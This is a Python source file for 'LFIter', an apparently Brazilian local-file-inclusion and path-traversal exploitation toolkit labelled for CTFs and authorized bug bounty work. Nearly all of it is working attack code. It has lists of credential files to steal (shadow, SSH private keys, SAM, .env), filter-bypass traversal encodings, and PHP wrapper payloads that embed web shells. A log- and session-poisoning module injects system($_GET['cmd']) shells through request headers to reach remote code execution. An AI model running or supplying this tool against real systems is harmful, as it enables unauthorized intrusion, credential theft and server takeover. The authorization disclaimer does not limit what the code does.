#!/usr/bin/env python3
"""
LFIter — LFI/Path Traversal Exploitation Toolkit
Para uso em CTFs e Bug Bounty (apenas em ambientes autorizados).

Uso:
  python3 lfiter.py -u "http://alvo.com/page.php?file=FUZZ" --all
  python3 lfiter.py -u "http://alvo.com/page.php?file=FUZZ" --wrappers --file config.php
  python3 lfiter.py -u "http://alvo.com/page.php?file=FUZZ" --traversal --prefix "/var/www/html/app"
  python3 lfiter.py -u "http://alvo.com/index.php" --fuzz --threads 20

Dependências: pip install requests
"""

import argparse
import base64
import json
import re
import sys
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from typing import Optional

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    print("[!] Instale dependências: pip install requests")
    sys.exit(1)

R  = "\033[91m"; G  = "\033[92m"; Y  = "\033[93m"
B  = "\033[94m"; M  = "\033[95m"; C  = "\033[96m"
W  = "\033[0m";  BO = "\033[1m";  DIM = "\033[2m"

def c(color: str, text: str) -> str:
    return f"{color}{text}{W}"

BANNER = (
    f"\n{C}{BO}\n"
    "  _      ______ ___ _            \n"
    " | |    |  ____|_ _| |_ ___ _ __ \n"
    " | |    | |__   | || __/ _ \\ '__|\n"
    " | |    |  __|  | || ||  __/ |   \n"
    " | |____| |    _|_| \\__\\___|_|  \n"
    " |______|_|   |_____|            \n"
    f"{W}{Y} LFI / Path Traversal Toolkit  |  CTF & Bug Bounty Edition{W}\n"
    f"{DIM} Use somente em sistemas que você tem autorização para testar{W}\n"
)

# ── Wordlists embutidas ────────────────────────────────────────────────────────

PARAM_WORDLIST = [
    "file", "page", "path", "lang", "include", "inc", "dir", "doc",
    "template", "view", "load", "read", "url", "src", "content", "module",
    "filename", "conf", "layout", "action", "folder", "root", "pg", "style",
    "pdf", "p", "q", "location", "place", "site", "cat", "category",
    "news", "type", "ref", "feed", "ctrl", "show", "display", "data",
    "redirect", "goto", "target", "open", "link", "fetch", "import",
]

SENSITIVE_LINUX = [
    "/etc/passwd", "/etc/shadow", "/etc/hosts", "/etc/hostname",
    "/etc/os-release", "/etc/crontab",
    "/etc/php/7.4/apache2/php.ini", "/etc/php/8.0/apache2/php.ini",
    "/etc/apache2/apache2.conf", "/etc/apache2/sites-enabled/000-default.conf",
    "/etc/nginx/nginx.conf", "/etc/nginx/sites-enabled/default",
    "/proc/version", "/proc/cmdline", "/proc/self/environ",
    "/proc/self/cmdline", "/proc/self/status", "/proc/self/fd/0",
    "/var/www/html/.env", "/var/www/html/config.php",
    "/var/www/html/wp-config.php", "/var/www/html/configuration.php",
    "/var/www/html/config/database.php",
    "/root/.bash_history", "/root/.ssh/id_rsa",
    "/home/www/.bash_history", "/home/user/.ssh/id_rsa",
    "/var/log/apache2/access.log", "/var/log/apache2/error.log",
    "/var/log/nginx/access.log", "/var/log/nginx/error.log",
    "/var/log/auth.log", "/var/log/syslog", "/var/log/mail.log",
]

SENSITIVE_WINDOWS = [
    "C:/Windows/win.ini", "C:/Windows/System32/drivers/etc/hosts",
    "C:/boot.ini", "C:/inetpub/wwwroot/web.config",
    "C:/xampp/apache/conf/httpd.conf", "C:/xampp/htdocs/config.php",
    "C:/Windows/System32/config/SAM", "C:/Users/Administrator/.ssh/id_rsa",
    "C:/Windows/repair/sam", "C:/Windows/repair/system",
    "C:/ProgramData/MySQL/MySQL Server 5.5/my.ini",
    "../../../../../../Windows/win.ini", "../../../../../../boot.ini",
]

LOG_FILES = [
    "/var/log/apache2/access.log", "/var/log/apache2/error.log",
    "/var/log/nginx/access.log", "/var/log/nginx/error.log",
    "/var/log/auth.log", "/var/log/syslog",
    "/var/log/mail.log", "/var/log/vsftpd.log",
    "/proc/self/environ",
]

# Strings que indicam inclusão bem-sucedida, agrupadas por tipo de arquivo
LFI_SIGNATURES = {
    "passwd":  ["root:x:0:0", "daemon:", "/bin/bash", "/bin/sh", "/home/"],
    "win_ini": ["[extensions]", "for 16-bit", "[fonts]"],
    "environ": ["HTTP_USER_AGENT", "REQUEST_METHOD", "HTTP_HOST", "DOCUMENT_ROOT"],
    "php_src": ["<?php", "<?=", "require(", "include(", "define("],
    "env_file": ["DB_PASSWORD", "APP_KEY", "DATABASE_URL", "SECRET_KEY"],
    "ssh_key": ["BEGIN RSA PRIVATE", "BEGIN OPENSSH PRIVATE", "BEGIN EC PRIVATE"],
    "rce":     ["uid=", "gid=", "groups="],
    "generic": ["root", "localhost", "127.0.0.1"],
}

BLOCK_STRINGS = [
    "not allowed", "not permitted", "access denied", "forbidden",
    "invalid", "no direct", "hack", "attempt", "sorry",
]

# ── Dataclasses ────────────────────────────────────────────────────────────────

@dataclass
class Finding:
    module:   str
    payload:  str
    url:      str
    status:   int
    size:     int
    evidence: str
    decoded:  str = ""

@dataclass
class ScanConfig:
    url_template: str
    os_target:    str  = "Linux"
    timeout:      int  = 10
    threads:      int  = 10
    proxies:      dict = field(default_factory=dict)
    headers:      dict = field(default_factory=dict)
    prefix:       str  = ""
    output_file:  str  = ""
    verbose:      bool = False

# ── BypassEngine ──────────────────────────────────────────────────────────────
#
# Núcleo da ferramenta. Gera variantes de path traversal para contornar
# diferentes tipos de filtros (WAF, validação em código, extensão forçada).
# Todas as outras funções chamam BypassEngine.generate() para montar payloads.

class BypassEngine:

    @staticmethod
    def _traversal_variants(n: int) -> list[str]:
        """13 técnicas de traversal para n níveis de profundidade."""
        seg = "../"
        return [
            seg * n,                                    # direto
            ("..../" * n).replace("..../", "....//"),   # bypassa remoção simples de ../
            "..././" * n,                               # variação do double-dot
            "%2e%2e/" * n,                              # URL encode do ponto
            "..%2f" * n,                                # encode da barra
            "%252e%252e%252f" * n,                      # double encode
            "..%c0%af" * n,                             # overlong UTF-8 para /
            "..%ef%bc%8f" * n,                          # full-width slash
            "..\\" * n,                                 # Windows backslash
            (seg * n) + "%00",                          # null byte — trunca extensão forçada
            (seg * n) + "\x00",                         # null byte raw
            "..%2f%2f" * n,                             # barra dupla encoded
            "..%2F" * n,                                # barra uppercase
        ]

    @staticmethod
    def generate(target_path: str, rules: dict) -> list[str]:
        prefix    = rules.get("requires_prefix", "")
        blocks_dd = rules.get("blocks_dotdot", False)
        blocks_nb = rules.get("blocks_null", False)
        extension = rules.get("extension_check", "")

        results = []

        if prefix and not target_path.startswith(prefix):
            depth = max(prefix.count("/"), 4)
            for trav in BypassEngine._traversal_variants(depth):
                payload = f"{prefix}/{trav}{target_path.lstrip('/')}"
                if extension and not payload.endswith(extension):
                    payload += "%00" + extension
                results.append(payload)
        else:
            for depth in range(2, 9):
                for trav in BypassEngine._traversal_variants(depth):
                    payload = f"{trav}{target_path.lstrip('/')}"
                    if extension and not payload.endswith(extension):
                        payload += "%00" + extension
                    results.append(payload)
            results.append(target_path)

        filtered = [
            p for p in results
            if not (blocks_dd and "../.." in p)
            and not (blocks_nb and ("%00" in p or "\x00" in p))
        ]

        seen, out = set(), []
        for p in filtered:
            if p not in seen:
                seen.add(p)
                out.append(p)
        return out

# ── Helpers HTTP ──────────────────────────────────────────────────────────────

def build_url(template: str, payload: str) -> str:
    return template.replace("FUZZ", payload)

def do_request(url: str, cfg: ScanConfig, method: str = "GET",
               post_data: Optional[str] = None,
               extra_headers: Optional[dict] = None) -> Optional[requests.Response]:
    headers = {**cfg.headers}
    if extra_headers:
        headers.update(extra_headers)
    try:
        if method == "POST":
            return requests.post(url, data=post_data, headers=headers,
                                 verify=False, timeout=cfg.timeout,
                                 proxies=cfg.proxies, allow_redirects=True)
        return requests.get(url, headers=headers, verify=False,
                            timeout=cfg.timeout, proxies=cfg.proxies,
                            allow_redirects=True)
    except requests.exceptions.RequestException:
        return None

def looks_like_lfi(content: str) -> bool:
    return any(s in content for sigs in LFI_SIGNATURES.values() for s in sigs)

def is_blocked(content: str) -> bool:
    return any(b in content.lower() for b in BLOCK_STRINGS)

def detect_evidence(content: str) -> str:
    for sigs in LFI_SIGNATURES.values():
        for s in sigs:
            if s in content:
                idx = content.find(s)
                return content[max(0, idx-20):idx+80].replace("\n", "\\n")
    return content[:100].replace("\n", "\\n")

def decode_b64_in_response(content: str) -> Optional[str]:
    matches = re.findall(r'[A-Za-z0-9+/]{40,}={0,2}', content)
    if not matches:
        return None
    longest = max(matches, key=len)
    try:
        pad = 4 - len(longest) % 4
        if pad != 4:
            longest += "=" * pad
        return base64.b64decode(longest).decode("utf-8", errors="replace")
    except Exception:
        return None

# ── Módulo 0 — Detecção de filtros ───────────────────────────────────────────

def probe_filters(cfg: ScanConfig) -> dict:
    """
    Envia 6 probes de diagnóstico antes do scan principal para detectar
    automaticamente quais filtros o servidor aplica. O resultado é passado
    para o BypassEngine em todos os módulos seguintes.
    """
    print(f"\n{B}[*] Detectando filtros e regras do servidor...{W}")
    rules = {
        "requires_prefix": cfg.prefix,
        "blocks_dotdot":   False,
        "blocks_slash":    False,
        "blocks_null":     False,
        "extension_check": "",
    }

    probes = [
        ("/etc/passwd",              "direct_abs"),
        ("../../etc/passwd",         "dotdot_2"),
        ("....//....//etc/passwd",   "dotdot_bypass"),
        ("%2e%2e/%2e%2e/etc/passwd", "encoded_dot"),
        ("../../etc/passwd%00",      "null_byte"),
        ("../../etc/passwd%00.php",  "null_ext"),
    ]

    for payload, name in probes:
        resp = do_request(build_url(cfg.url_template, payload), cfg)
        if resp is None:
            continue
        hit     = looks_like_lfi(resp.text)
        blocked = is_blocked(resp.text)
        sym     = f"{G}[HIT]{W}" if hit else (f"{R}[BLK]{W}" if blocked else f"{DIM}[---]{W}")
        print(f"  {sym} {name:<18} → HTTP {resp.status_code}  {len(resp.text)}B")

        if name == "dotdot_2" and blocked:
            rules["blocks_dotdot"] = True
            print(f"       {Y}↳ Filtro '../..' detectado{W}")
        if name == "null_byte" and blocked:
            rules["blocks_null"] = True
            print(f"       {Y}↳ Filtro null byte detectado{W}")
        if name == "null_ext" and hit:
            rules["extension_check"] = ".php"
            print(f"       {Y}↳ Extensão forçada (.php) — null byte bypassa{W}")

    if not rules["requires_prefix"]:
        print(f"  {Y}[!]{W} Prefixo não fornecido — se houver bloqueio, use --prefix")

    print(f"\n  {BO}Regras detectadas:{W}")
    for k, v in rules.items():
        print(f"    {DIM}{k:<22}{W} = {c(Y, str(v)) if v else c(DIM, str(v))}")

    return rules

# ── Módulo 1 — Path Traversal ─────────────────────────────────────────────────

def _test_traversal_payload(args):
    payload, target_file, cfg, rules = args
    url  = build_url(cfg.url_template, urllib.parse.quote(payload, safe=":/?=&%"))
    resp = do_request(url, cfg)
    if resp and looks_like_lfi(resp.text):
        return Finding(
            module   = "traversal",
            payload  = payload,
            url      = url,
            status   = resp.status_code,
            size     = len(resp.text),
            evidence = detect_evidence(resp.text),
            decoded  = decode_b64_in_response(resp.text) or "",
        )
    return None

def scan_traversal(cfg: ScanConfig, rules: dict) -> list[Finding]:
    print(f"\n{B}{'═'*60}{W}")
    print(f"{B} MÓDULO 1 — Path Traversal / Arquivos Sensíveis{W}")
    print(f"{B}{'═'*60}{W}")

    files = SENSITIVE_LINUX if cfg.os_target == "Linux" else SENSITIVE_WINDOWS
    tasks = [(p, f, cfg, rules) for f in files for p in BypassEngine.generate(f, rules)]

    print(f"  {DIM}{len(files)} arquivos × variantes = {len(tasks)} payloads  [{cfg.threads} threads]{W}\n")

    findings, reported = [], set()
    with ThreadPoolExecutor(max_workers=cfg.threads) as ex:
        futures = {ex.submit(_test_traversal_payload, t): t for t in tasks}
        for fut in as_completed(futures):
            result = fut.result()
            _, target_file, *_ = futures[fut]
            if result and target_file not in reported:
                reported.add(target_file)
                print(f"  {G}[FOUND]{W} {c(BO, target_file)}")
                print(f"         payload  : {result.payload[:100]}")
                print(f"         status   : {result.status}  |  {result.size}B")
                print(f"         evidence : {c(Y, result.evidence[:120])}")
                if result.decoded:
                    print(f"         decoded  :\n{c(C, result.decoded[:500])}")
                print()
                findings.append(result)
            elif not result and cfg.verbose:
                payload, *_ = futures[fut]
                print(f"  {DIM}[---] {payload[:80]}{W}")

    if not findings:
        print(f"  {R}[!]{W} Nenhum arquivo encontrado via traversal")
    return findings

# ── Módulo 2 — PHP Wrappers ───────────────────────────────────────────────────

def _build_wrappers(target_file: str, rules: dict) -> dict[str, str]:
    prefix  = rules.get("requires_prefix", "")
    b64_cmd = base64.b64encode(b"<?php system($_GET['cmd']); ?>").decode()

    def resource(f: str) -> str:
        """Resolve o resource do wrapper respeitando prefixo obrigatório."""
        if prefix and not f.startswith(prefix):
            variants = BypassEngine.generate(f, rules)
            return variants[0] if variants else f
        return f

    res = resource(target_file)
    w   = {}

    w["filter/base64"]     = f"php://filter/read=convert.base64-encode/resource={res}"
    w["filter/rot13"]      = f"php://filter/read=string.rot13/resource={res}"
    w["filter/strip_tags"] = f"php://filter/read=string.strip_tags/resource={res}"
    w["filter/iconv_b64"]  = f"php://filter/convert.iconv.UTF-8.UTF-16/convert.base64-encode/resource={res}"
    w["filter/zlib_b64"]   = f"php://filter/zlib.deflate/convert.base64-encode/resource={res}"
    # filter chain — RCE sem upload em configs com allow_url_include
    w["filter/chain-rce"]  = f"php://filter/convert.iconv.UTF-8.UTF-7|convert.base64-decode/resource={res}"

    # Quando há prefixo, testa filter com traversal embutido no resource
    if prefix:
        for variant in BypassEngine.generate("/etc/passwd", rules)[:3]:
            w[f"filter/b64+traverse({variant[:30]})"] = \
                f"php://filter/read=convert.base64-encode/resource={variant}"

    w["data/plain-rce"]  = "data://text/plain,<?php system($_GET['cmd']); ?>"
    w["data/base64-rce"] = f"data://text/plain;base64,{b64_cmd}"
    w["data/html-rce"]   = "data://text/html,<?php system($_GET['cmd']); ?>"
    w["input/post-rce"]  = "php://input"
    w["expect/id"]       = "expect://id"
    w["expect/whoami"]   = "expect://whoami"
    w["expect/uname"]    = "expect://uname -a"
    # zip:// e phar:// requerem upload prévio de arquivo malicioso
    w["zip/shell"]       = "zip:///var/www/html/uploads/shell.zip#shell.php"
    w["phar/shell"]      = "phar:///var/www/html/uploads/shell.phar/shell.php"

    return w

def scan_php_wrappers(cfg: ScanConfig, rules: dict) -> list[Finding]:
    print(f"\n{B}{'═'*60}{W}")
    print(f"{B} MÓDULO 2 — PHP Wrappers{W}")
    print(f"{B}{'═'*60}{W}")

    target_file = cfg.headers.get("_target_file", "index.php")
    wrappers    = _build_wrappers(target_file, rules)
    findings    = []

    print(f"  {DIM}Testando {len(wrappers)} wrappers...{W}\n")

    for name, wrapper in wrappers.items():
        encoded = urllib.parse.quote(wrapper, safe=":/?=&+|")
        url     = build_url(cfg.url_template, encoded)

        if name == "input/post-rce":
            resp = do_request(url, cfg, method="POST",
                              post_data="<?php system('id'); ?>",
                              extra_headers={"Content-Type": "application/x-www-form-urlencoded"})
        else:
            resp = do_request(url, cfg)

        if resp is None:
            print(f"  {R}[ERR]{W} {name}")
            continue

        content  = resp.text
        blocked  = is_blocked(content)
        is_b64   = "base64" in name or "b64" in name
        decoded  = decode_b64_in_response(content) if is_b64 else None
        check_in = decoded if decoded else content
        hit      = looks_like_lfi(check_in) or (
                       not blocked and resp.status_code == 200
                       and len(content) > 30 and is_b64 and decoded
                   )

        if hit:
            print(f"  {G}[FOUND]{W} {c(BO, name)}")
            print(f"         wrapper  : {wrapper[:100]}")
            print(f"         status   : {resp.status_code}  |  {len(content)}B")
            if decoded:
                print(f"         decoded  :\n{c(C, decoded[:600])}")
            else:
                print(f"         evidence : {c(Y, detect_evidence(content)[:120])}")
            print()
            findings.append(Finding(
                module   = "wrappers",
                payload  = wrapper,
                url      = url,
                status   = resp.status_code,
                size     = len(content),
                evidence = detect_evidence(check_in),
                decoded  = decoded or "",
            ))
        else:
            print(f"  {R}[BLK]{W} {name}" if blocked else f"  {DIM}[---]{W} {name}")

    if not findings:
        print(f"\n  {R}[!]{W} Nenhum wrapper funcionou")
    return findings

# ── Módulo 3 — Log Poisoning ──────────────────────────────────────────────────

# Variantes de payload PHP para contornar disable_functions parcial
PHP_PAYLOADS = {
    "system":     "<?php system($_GET['cmd']); ?>",
    "passthru":   "<?php passthru($_GET['cmd']); ?>",
    "exec":       "<?php echo exec($_GET['cmd']); ?>",
    "shell_exec": "<?php echo shell_exec($_GET['cmd']); ?>",
    "popen":      "<?php $h=popen($_GET['cmd'],'r');while(!feof($h))echo fgets($h);pclose($h); ?>",
}

def _inject_and_test(log_path: str, php_payload: str,
                     cfg: ScanConfig, rules: dict) -> Optional[Finding]:
    for trav in BypassEngine.generate(log_path, rules)[:5]:
        test_url = build_url(cfg.url_template,
                             urllib.parse.quote(trav, safe=":/?=&%")) + "&cmd=id"
        resp = do_request(test_url, cfg)
        if resp and ("uid=" in resp.text or "www-data" in resp.text):
            return Finding(
                module   = "log_poisoning",
                payload  = trav,
                url      = test_url,
                status   = resp.status_code,
                size     = len(resp.text),
                evidence = detect_evidence(resp.text),
            )
    return None

def scan_log_poisoning(cfg: ScanConfig, rules: dict) -> list[Finding]:
    print(f"\n{B}{'═'*60}{W}")
    print(f"{B} MÓDULO 3 — Log Poisoning → RCE{W}")
    print(f"{B}{'═'*60}{W}\n")

    findings = []

    for php_name, php_payload in PHP_PAYLOADS.items():
        print(f"  {Y}[INJ]{W} Payload={php_name}  Injetando em User-Agent e Referer...")
        do_request(build_url(cfg.url_template, "/"), cfg,
                   extra_headers={"User-Agent": php_payload})
        do_request(build_url(cfg.url_template, "/"), cfg,
                   extra_headers={"Referer": php_payload})

        for log in LOG_FILES:
            result = _inject_and_test(log, php_payload, cfg, rules)
            if result:
                print(f"  {G}[RCE!]{W} {c(BO, log)}  via {php_name}")
                print(f"         url      : {result.url}")
                print(f"         evidence : {c(Y, result.evidence[:150])}")
                print()
                findings.append(result)

        # Se há PHPSESSID no cookie, tenta session poisoning
        sess_match = re.search(r'PHPSESSID=([a-zA-Z0-9]+)', cfg.headers.get("Cookie", ""))
        if sess_match:
            sess_path = f"/var/lib/php/sessions/sess_{sess_match.group(1)}"
            result = _inject_and_test(sess_path, php_payload, cfg, rules)
            if result:
                print(f"  {G}[RCE!]{W} PHP Session poisoning  {sess_path}")
                findings.append(result)

    if not findings:
        print(f"  {R}[!]{W} Log poisoning não confirmou RCE")
        print(f"  {DIM}    Verifique se os logs do servidor são acessíveis via LFI{W}")
    return findings

# ── Módulo 4 — Fuzzing de Parâmetros ─────────────────────────────────────────

def _test_param(args):
    param, base_url, rules, cfg = args
    sep = "&" if "?" in base_url else "?"
    for probe in BypassEngine.generate("/etc/passwd", rules)[:6]:
        url  = f"{base_url}{sep}{param}={urllib.parse.quote(probe, safe=':/?=&%')}"
        resp = do_request(url, cfg)
        if resp and looks_like_lfi(resp.text):
            return Finding(
                module   = "fuzz",
                payload  = f"{param}={probe}",
                url      = url,
                status   = resp.status_code,
                size     = len(resp.text),
                evidence = detect_evidence(resp.text),
            )
    return None

def scan_fuzz_params(cfg: ScanConfig, rules: dict, wordlist_path: str = "") -> list[Finding]:
    print(f"\n{B}{'═'*60}{W}")
    print(f"{B} MÓDULO 4 — Fuzzing de Parâmetros{W}")
    print(f"{B}{'═'*60}{W}\n")

    try:
        if wordlist_path:
            with open(wordlist_path, "r", errors="ignore") as f:
                params = [l.strip() for l in f if l.strip()]
            print(f"  {DIM}Wordlist externa: {len(params)} parâmetros{W}")
        else:
            params = PARAM_WORDLIST
            print(f"  {DIM}Wordlist embutida: {len(params)} parâmetros{W}")
    except FileNotFoundError:
        params = PARAM_WORDLIST
        print(f"  {Y}[!]{W} Wordlist não encontrada — usando embutida ({len(params)} params)")

    base_url = cfg.url_template.split("?")[0] if "FUZZ" not in cfg.url_template.split("?")[0] else cfg.url_template
    tasks    = [(p, base_url, rules, cfg) for p in params]
    findings = []

    print(f"  {DIM}Testando {len(params)} parâmetros  [{cfg.threads} threads]{W}\n")

    with ThreadPoolExecutor(max_workers=cfg.threads) as ex:
        futures = {ex.submit(_test_param, t): t for t in tasks}
        for fut in as_completed(futures):
            result = fut.result()
            param, *_ = futures[fut]
            if result:
                print(f"  {G}[VULN]{W} Parâmetro: {c(BO, param)}")
                print(f"         url      : {result.url}")
                print(f"         evidence : {c(Y, result.evidence[:120])}")
                print()
                findings.append(result)
            elif cfg.verbose:
                print(f"  {DIM}[---] {param}{W}")

    if not findings:
        print(f"  {R}[!]{W} Nenhum parâmetro vulnerável encontrado")
    return findings

# ── Output ────────────────────────────────────────────────────────────────────

def print_summary(all_findings: list[Finding]) -> None:
    print(f"\n{M}{'═'*60}{W}")
    print(f"{M}{BO} RESUMO FINAL{W}")
    print(f"{M}{'═'*60}{W}\n")

    if not all_findings:
        print(f"  {R}Nenhum finding confirmado.{W}")
        return

    by_module: dict[str, list[Finding]] = {}
    for f in all_findings:
        by_module.setdefault(f.module, []).append(f)

    for module, findings in by_module.items():
        print(f"  {G}[{module.upper()}]{W}  {len(findings)} finding(s)")
        for i, f in enumerate(findings, 1):
            print(f"    {i}. {c(BO, f.payload[:80])}")
            print(f"       URL      : {f.url[:100]}")
            print(f"       Evidência: {c(Y, f.evidence[:100])}")
            if f.decoded:
                print(f"       Decoded  : {c(C, f.decoded[:200].replace(chr(10), chr(92)+'n'))}")
        print()

def save_output(all_findings: list[Finding], path: str) -> None:
    data = [
        {
            "module":   f.module,
            "payload":  f.payload,
            "url":      f.url,
            "status":   f.status,
            "size":     f.size,
            "evidence": f.evidence,
            "decoded":  f.decoded[:2000] if f.decoded else "",
        }
        for f in all_findings
    ]
    ext = path.rsplit(".", 1)[-1].lower() if "." in path else "json"
    with open(path, "w") as fh:
        if ext == "json":
            json.dump(data, fh, indent=2, ensure_ascii=False)
        else:
            for d in data:
                fh.write(f"[{d['module'].upper()}] {d['payload']}\n")
                fh.write(f"  URL     : {d['url']}\n")
                fh.write(f"  Status  : {d['status']}\n")
                fh.write(f"  Evidence: {d['evidence']}\n")
                if d['decoded']:
                    fh.write(f"  Decoded : {d['decoded'][:500]}\n")
                fh.write("\n")
    print(f"\n  {G}[+]{W} Resultados salvos em: {c(BO, path)}")

# ── CLI ───────────────────────────────────────────────────────────────────────

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        prog="lfiter.py",
        description="LFIter — LFI / Path Traversal Toolkit — CTF & Bug Bounty",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
exemplos:
  # Scan completo com auto-detecção de filtros
  python3 lfiter.py -u "http://alvo.com/test.php?view=FUZZ" --all

  # Com prefixo obrigatório (ex: CTF com filtro de path)
  python3 lfiter.py -u "http://alvo.com/test.php?view=FUZZ" --all \\
      --prefix "/var/www/html/development_testing"

  # Só wrappers, arquivo-alvo específico
  python3 lfiter.py -u "http://alvo.com/test.php?view=FUZZ" \\
      --wrappers --file config.php

  # Fuzzing de parâmetros + wordlist externa, 20 threads
  python3 lfiter.py -u "http://alvo.com/index.php" \\
      --fuzz --wordlist params.txt --threads 20

  # Com proxy Burp + cookie + salvar JSON
  python3 lfiter.py -u "http://alvo.com/?p=FUZZ" --all \\
      --proxy http://127.0.0.1:8080 \\
      --cookie "PHPSESSID=abc123" \\
      --output resultados.json
        """
    )

    p.add_argument("-u", "--url",          required=True,
                   help="URL com FUZZ no parâmetro vulnerável")
    p.add_argument("-f", "--file",          default="index.php",
                   help="Arquivo PHP alvo para wrappers (default: index.php)")
    p.add_argument("--os",                  choices=["Linux", "Windows"], default="Linux",
                   help="SO alvo (default: Linux)")
    p.add_argument("--prefix",              default="",
                   help="Prefixo obrigatório no payload (bypass de filtro de path)")
    p.add_argument("--cookie",              default="",
                   help="Cookie  ex: PHPSESSID=abc123")
    p.add_argument("--header",              action="append", default=[],
                   help="Header extra (repetível)  ex: --header 'X-Token: abc'")
    p.add_argument("--proxy",               default="",
                   help="Proxy HTTP/S  ex: http://127.0.0.1:8080")
    p.add_argument("--timeout",             type=int, default=10)
    p.add_argument("--threads",             type=int, default=10,
                   help="Threads para módulos paralelos (default: 10)")
    p.add_argument("--wordlist",            default="",
                   help="Wordlist de parâmetros para --fuzz")
    p.add_argument("--output",              default="",
                   help="Salvar findings em arquivo .json ou .txt")
    p.add_argument("--no-auto-detect",      action="store_true",
                   help="Pula detecção automática de filtros")
    p.add_argument("-v", "--verbose",       action="store_true",
                   help="Mostra payloads que falharam também")

    g = p.add_argument_group("Módulos (escolha um ou mais, ou --all)")
    g.add_argument("--all",       action="store_true", help="Executa todos os módulos")
    g.add_argument("--traversal", action="store_true", help="Path traversal + arquivos sensíveis")
    g.add_argument("--wrappers",  action="store_true", help="PHP wrappers (filter, data, expect, phar, zip)")
    g.add_argument("--log",       action="store_true", help="Log poisoning → RCE")
    g.add_argument("--fuzz",      action="store_true", help="Fuzzing de parâmetros vulneráveis")

    return p.parse_args()


def main() -> None:
    print(BANNER)
    args = parse_args()

    headers: dict = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
        "_target_file": args.file,  # chave interna — não é enviada nas requisições
    }
    if args.cookie:
        headers["Cookie"] = args.cookie
    for h in args.header:
        k, _, v = h.partition(":")
        if k.strip():
            headers[k.strip()] = v.strip()

    proxies = {"http": args.proxy, "https": args.proxy} if args.proxy else {}

    cfg = ScanConfig(
        url_template = args.url,
        os_target    = args.os,
        timeout      = args.timeout,
        threads      = args.threads,
        proxies      = proxies,
        headers      = headers,
        prefix       = args.prefix,
        output_file  = args.output,
        verbose      = args.verbose,
    )

    print(f"  {BO}Alvo    :{W} {args.url}")
    print(f"  {BO}SO      :{W} {args.os}")
    print(f"  {BO}Arquivo :{W} {args.file}")
    print(f"  {BO}Threads :{W} {args.threads}")
    if args.prefix:
        print(f"  {BO}Prefixo :{W} {args.prefix}")
    if args.proxy:
        print(f"  {BO}Proxy   :{W} {args.proxy}")
    print(f"  {BO}Início  :{W} {time.strftime('%Y-%m-%d %H:%M:%S')}")

    if not args.no_auto_detect:
        rules = probe_filters(cfg)
        if args.prefix and not rules["requires_prefix"]:
            rules["requires_prefix"] = args.prefix
    else:
        rules = {
            "requires_prefix": args.prefix,
            "blocks_dotdot":   False,
            "blocks_slash":    False,
            "blocks_null":     False,
            "extension_check": "",
        }

    all_findings: list[Finding] = []
    run_all = args.all

    if run_all or args.traversal:
        all_findings += scan_traversal(cfg, rules)
    if run_all or args.wrappers:
        all_findings += scan_php_wrappers(cfg, rules)
    if run_all or args.log:
        all_findings += scan_log_poisoning(cfg, rules)
    if run_all or args.fuzz:
        all_findings += scan_fuzz_params(cfg, rules, args.wordlist)

    if not any([run_all, args.traversal, args.wrappers, args.log, args.fuzz]):
        print(f"\n{Y}[!] Nenhum módulo selecionado.{W}")
        print("    Use --all ou: --traversal, --wrappers, --log, --fuzz")
        sys.exit(1)

    print_summary(all_findings)

    if args.output and all_findings:
        save_output(all_findings, args.output)

    print(f"\n  {DIM}Fim: {time.strftime('%Y-%m-%d %H:%M:%S')}  |  {len(all_findings)} finding(s) total{W}\n")


if __name__ == "__main__":
    main()